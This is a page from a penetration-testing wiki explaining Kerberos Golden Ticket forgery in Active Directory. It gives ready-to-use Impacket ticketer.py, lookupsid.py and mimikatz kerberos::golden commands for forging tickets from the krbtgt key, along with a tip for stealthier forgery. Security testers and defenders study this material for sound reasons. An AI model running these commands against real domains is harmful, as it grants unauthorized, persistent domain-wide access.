---
authors: ShutdownRepo
category: ad
---

# Golden tickets

## Theory

The long-term key of the `krbtgt` account can be used to forge a special TGT (Ticket Granting Ticket) that can later be used with [Pass-the-ticket](../pass-the/ptt.md) to access any resource within the AD domain. The `krbtgt`'s key is used to encrypt the PAC. In a Golden Ticket scenario, an attacker that has knowledge of the `krbtgt` long-term key, will usually forge a PAC indicating that the user belongs to privileged groups. This PAC will be embedded in a forged TGT. The TGT will be used to request Service Tickets than will then feature the PAC presented in the TGT, hence granting lots of access to the attacker.

## Practice

> [!IMPORTANT]
> When forging tickets, before November 2021 updates, the `user-id` and `groups-ids` were useful but the `username` supplied was mostly useless. As of Nov. 2021 updates, if the `username` supplied doesn't exist in Active Directory, the ticket gets rejected. This also applies to Silver Tickets.

In order to craft a golden ticket, testers need to find the `krbtgt`'s RC4 key (i.e. NT hash) or AES key (128 or 256 bits). In most cases, this can only be achieved with domain admin privileges through a [DCSync attack](../../credentials/dumping/dcsync.md). Because of this, golden tickets only allow lateral movement and not privilege escalation.

> [!TIP]
> Microsoft now uses AES 256 bits by default. Using this encryption algorithm (instead of giving the NThash) will be stealthier.

::: tabs

=== UNIX-like

There are [Impacket](https://github.com/SecureAuthCorp/impacket) scripts for each step of a golden ticket creation : retrieving the `krbtgt`, retrieving the domain SID, creating the golden ticket.

```bash
# Find the domain SID
lookupsid.py -hashes "ffffffffffffffffffffffffffffffff:$NT_HASH" "$DOMAIN/$USER@$DC_HOST" 0

# Create the golden ticket (with an RC4 key, i.e. NT hash)
ticketer.py -nthash "$KRBTGT_NT_HASH" -domain-sid "$DOMAIN_SID" -domain "$DOMAIN" $USER

# Create the golden ticket (with an AES 128/256bits key)
ticketer.py -aesKey "$KRBTGT_AES_KEY" -domain-sid "$DOMAIN_SID" -domain "$DOMAIN" $USER

# Create the golden ticket (with an RC4 key, i.e. NT hash) with custom user/groups ids
ticketer.py -nthash "$KRBTGT_NT_HASH" -domain-sid "$DOMAIN_SID" -domain "$DOMAIN" -user-id "$USER_RID" -groups "$GROUPID1,$GROUPID2,..." $USER
```


=== Windows

On Windows, [mimikatz](https://github.com/gentilkiwi/mimikatz) (C) can be used with [`kerberos::golden`](https://tools.thehacker.recipes/mimikatz/modules/kerberos/golden) for this attack.

```bash
# with an NT hash
kerberos::golden /domain:$DOMAIN /sid:$DOMAIN_SID /rc4:$KRBTGT_NT_HASH /user:$USER /ptt

# with an AES 128 key
kerberos::golden /domain:$DOMAIN /sid:$DOMAIN_SID /aes128:$KRBTGT_AES_128_KEY /user:$USER /ptt

# with an AES 256 key
kerberos::golden /domain:$DOMAIN /sid:$DOMAIN_SID /aes256:$KRBTGT_AES_256_KEY /user:$USER /ptt
```

For both mimikatz and Rubeus, the `/ptt` flag is used to automatically [inject the ticket](../pass-the/ptt.md#injecting-the-ticket).

:::


> [!TIP]
> For Golden and Silver tickets, it's important to remember that, by default, [ticketer](https://github.com/SecureAuthCorp/impacket/blob/a16198c3312d8cfe25b329907b16463ea3143519/examples/ticketer.py#L740-L741) and [mimikatz](https://github.com/gentilkiwi/mimikatz/wiki/module-\~-kerberos) forge tickets containing PACs that say the user belongs to some well-known administrators groups (i.e. group ids 513, 512, 520, 518, 519). There are scenarios where these groups are not enough (special machines where even Domain Admins don't have local admin rights).
> 
> In these situations, testers can specify all the groups ids when creating the ticket. However, deny ACEs could actually prevent this from working. Encountering a Deny ACE preventing domain admins from logging on could be an issue when having all groups ids in the ticket, including the domain admin group id. This solution can also be really inconvenient in domains that have lots of groups.
> 
> Another solution to this is to look for a specific user with appropriate rights to impersonate and use [GoldenCopy](https://github.com/Dramelac/GoldenCopy) to generate a command that allows forging a ticket with specific values corresponding to the target user (sid, group ids, etc.). The values are gathered from a neo4j database.

![](<./assets/GoldenCopy.png>)

Using GoldenCopy for specific user impersonation{.caption}


## Resources

[https://en.hackndo.com/kerberos-silver-golden-tickets/](https://en.hackndo.com/kerberos-silver-golden-tickets/)

[https://adsecurity.org/?p=483](https://adsecurity.org/?p=483)